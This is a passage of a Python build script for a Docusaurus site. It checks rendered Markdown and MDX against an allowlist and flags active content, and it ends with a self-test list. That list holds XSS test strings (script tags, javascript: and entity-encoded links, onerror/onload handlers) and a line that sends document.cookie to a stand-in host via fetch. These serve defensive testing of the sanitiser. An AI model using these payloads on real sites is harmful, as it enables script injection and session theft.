    (re.compile(r"^\s*(import|export)\b", re.M), "MDX import/export statement"),
]


# Parser allowlist -------------------------------------------------------------
# Anything not listed here fails the build.
_ALLOWED_FRONT_MATTER_KEYS = {"title"}
_ALLOWED_TOKEN_TYPES = {
    "paragraph_open", "paragraph_close", "inline", "text", "softbreak", "hardbreak",
    "heading_open", "heading_close", "blockquote_open", "blockquote_close",
    "bullet_list_open", "bullet_list_close", "ordered_list_open", "ordered_list_close",
    "list_item_open", "list_item_close", "hr", "fence", "code_block", "code_inline",
    "em_open", "em_close", "strong_open", "strong_close", "s_open", "s_close",
    "link_open", "link_close", "image",
    "table_open", "table_close", "thead_open", "thead_close", "tbody_open",
    "tbody_close", "tr_open", "tr_close", "th_open", "th_close", "td_open", "td_close",
    "footnote_ref", "footnote_block_open", "footnote_block_close", "footnote_open",
    "footnote_close", "footnote_anchor", "footnote_reference_open",
    "footnote_reference_close",
}
_ALLOWED_HTML = re.compile(r"<br\s*/?>", re.I)
_ALLOWED_URL_SCHEMES = {"http", "https", "mailto"}
_FRONT_MATTER = re.compile(r"\A---\n(.*?)\n---\n", re.DOTALL)
_MD = MarkdownIt("commonmark", {"html": True}).enable(["table", "strikethrough"]).use(footnote_plugin)
_MD.validateLink = lambda url: True


def _url_violation(url):
    """None if `url` is a relative reference, fragment or an allowed scheme."""
    url = url.strip()
    match = re.match(r"([A-Za-z][A-Za-z0-9+.-]*):", url)
    if match and match.group(1).lower() not in _ALLOWED_URL_SCHEMES:
        return f"URL scheme {match.group(1).lower()}:"
    return None


def _walk(tokens, block_line):
    for token in tokens:
        line = token.map[0] + 1 if token.map else block_line
        yield token, line
        if token.children:
            yield from _walk(token.children, line)


def allowlist_violations(text):
    """[(line_no, label, snippet)] for anything outside the allowed Markdown subset."""
    found = []
    match = _FRONT_MATTER.match(text)
    body = text
    if match:
        for raw in match.group(1).split("\n"):
            key = raw.split(":", 1)[0].strip()
            if raw.strip() and not raw.startswith((" ", "\t")) and key not in _ALLOWED_FRONT_MATTER_KEYS:
                found.append((1, "front matter key not allowed", raw.strip()[:60]))
        body = "\n" * match.group(0).count("\n") + text[match.end():]
    for token, line in _walk(_MD.parse(body), 1):
        if token.type in ("html_block", "html_inline"):
            # html_block spans lines; every tag in it must be an allowed <br>.
            if not _ALLOWED_HTML.fullmatch(token.content.strip()):
                found.append((line, "raw HTML (only <br> is allowed)", token.content.strip()[:60]))
        elif token.type not in _ALLOWED_TOKEN_TYPES:
            found.append((line, f"unexpected Markdown construct {token.type}", token.content.strip()[:60]))
        elif token.type == "link_open" or token.type == "image":
            attr = "href" if token.type == "link_open" else "src"
            bad = _url_violation(token.attrGet(attr) or "")
            if bad:
                found.append((line, bad, (token.attrGet(attr) or "")[:60]))
    return found


_ADMONITION_TITLE_MARKDOWN = re.compile(r"^[ \t]*:::[A-Za-z]+[ \t]+[^\n]*[`*\[]", re.M)


def find_active_content(rendered, mdx=False):
    if mdx:
        rendered = "\n".join(
            "" if any(p.fullmatch(line.strip()) for p in _MDX_ALLOWED_LINES) else line
            for line in rendered.split("\n")
        )
    found = list(allowlist_violations(rendered))
    text = _FENCE.sub(lambda m: "\n" * m.group(0).count("\n"), rendered)
    title = _ADMONITION_TITLE_MARKDOWN.search(text)
    if title:
        found.append((text.count("\n", 0, title.start()) + 1,
                      "Markdown in an admonition title", title.group(0).strip()[:60]))
    text = _INLINE_CODE.sub("", text)
    for pattern, label in _ACTIVE_CONTENT:
        match = pattern.search(text)
        if match:
            line_no = text.count("\n", 0, match.start()) + 1
            found.append((line_no, label, match.group(0).strip()[:60]))
    return found


def check_active_content(wid, page_path, rendered, errors, mdx=False):
    for line_no, label, snippet in find_active_content(rendered, mdx):
        errors.append(
            f"docs-{wid}/{page_path}.md line {line_no}: found {label}: {snippet!r}."
        )


def check_docusaurus_markdown_format():
    config = os.path.join(SITE, "docusaurus.config.js")
    with open(config) as f:
        if not re.search(r"format\s*:\s*['\"]detect['\"]", f.read()):
            die(
                "site/docusaurus.config.js must set markdown.format to 'detect' so "
                ".md pages are plain CommonMark (no JSX/expressions); only .mdx is MDX."
            )


_SELF_TEST_CASES = [
    ("<script>alert(1)</script>", True),
    ("[x](javascript:alert(1))", True),
    ('<a href="x" onclick="alert(1)">x</a>', True),
    ("Hello {fetch('https://x.example/'+document.cookie)}", True),
    ('<a href={"java"+"script:alert(1)"}>x</a>', True),
    ('<a href="&#106;avascript:alert(1)">x</a>', True),
    ('<img\n  src="x"\n  onerror="alert(1)" />', True),
    ("<svg/onload=alert(1)>", True),
    ("export const a = 1;", True),
    ("import x from './y';", True),
    ('<ConfigBuilder data={scenarioData} onClick={x} />', True),
    ("<ConfigBuilder data={fetch('x')} />", True),
    ("text\n```bash\nexport A=1\n```\n<script>x</script>", True),
    ("```bash\nexport A=1\n<script>x</script>\n```", False),
    ("1. step\n\n   ```bash\n   export AWS_REGION=us-east-1\n   loadenv() { :; }\n   ```", False),
    ("````md\n```bash\nexport A=1\n```\n<script>x</script>\n````", False),
    ("<ConfigBuilder data={scenarioData} />", False),
    ("import ConfigBuilder from '@site/src/components/ConfigBuilder';\nimport scenarioData from '@site/src/generated/scenarios-ruby.json';", False),
    ("import Probe from '@site/src/../../content/probe.js';", True),
    ("import Probe from /* @site/src/ */ '../../content/probe.js';", True),
    ("import'./x.js'", True),
    ("export{a}", True),
    ("import data from '@site/src/generated/scenarios-ruby.json';", True),
    (":::warning `.fetch()` does not stream\nbody\n:::", True),
    (":::warning The fetch method does not stream\nbody with `code`\n:::", False),
    ("Use `<script>` and `{x}` inline; it's a < b & c.", False),
    ("a<br>b and a<br />b in a | table | cell |", False),
    ("<details><summary>x</summary>y</details>", True),
    ("[x](ftp://example.com/a) and [y](vbscript:x)", True),
    ("[ok](https://example.com/a?b=1#c) [rel](../a/b.md) [frag](#x) <https://example.com>", False),
    ("![x](data:image/svg+xml;base64,AAAA)", True),
    ("[x](javascript:alert(1)) and [y](JaVaScRiPt:alert(1))", True),
    ("[x](&#106;avascript:alert(1))", True),
    ("---\ntitle: A\nformat: mdx\n---\ntext", True),
    ("---\ntitle: A\n---\ntext", False),
    ("<password> not in code", True),
    ("Escaped \\{ brace and plain prose with 'quotes'.", False),
]


def self_test():
    failures = []
    for snippet, should_flag in _SELF_TEST_CASES:
        flagged = bool(find_active_content(snippet, mdx=("ConfigBuilder" in snippet or "@site/src" in snippet)))
        if flagged != should_flag:
            failures.append(f"{'missed' if should_flag else 'false positive'}: {snippet!r}")
    if failures:
        die("active-content self-test failed:\n  " + "\n  ".join(failures))
    print(f"  \u2713 active-content self-test: {len(_SELF_TEST_CASES)} cases")


def write_sidebar(wid, items):
    """Emit a Docusaurus sidebar: top-level docs (no category) first, then
    categories in first-seen order, each with its docs (by docId)."""
    top = [it for it in items if not it["category"]]
    cats = {}
    cat_order = []
    for it in items:
        if it["category"]:
            if it["category"] not in cats:
                cats[it["category"]] = []
                cat_order.append(it["category"])
            cats[it["category"]].append(it)

    entries = []
    for it in top:
        entries.append(json.dumps(it["id"]))
    for cat in cat_order:
        doc_ids = ",\n        ".join(json.dumps(it["id"]) for it in cats[cat])
        entries.append(
            "{\n"
            f"      type: 'category',\n"
            f"      label: {json.dumps(cat)},\n"
            f"      collapsed: false,\n"
            f"      items: [\n        {doc_ids}\n      ],\n"
            "    }"
        )
    body = ",\n    ".join(entries)
    content = (
        "// AUTO-GENERATED by generate.py — do not edit by hand.\n"
        "// @ts-check\n"
        "/** @type {import('@docusaurus/plugin-content-docs').SidebarsConfig} */\n"
        "const sidebars = {\n"
        f"  {wid}Sidebar: [\n    {body}\n  ],\n"
        "};\n"
        "module.exports = sidebars;\n"
    )
    with open(os.path.join(SITE, f"sidebars-{wid}.js"), "w") as f:
        f.write(content)


if __name__ == "__main__":
    if "--self-test" in sys.argv[1:]:
        self_test()
    else:
        main()
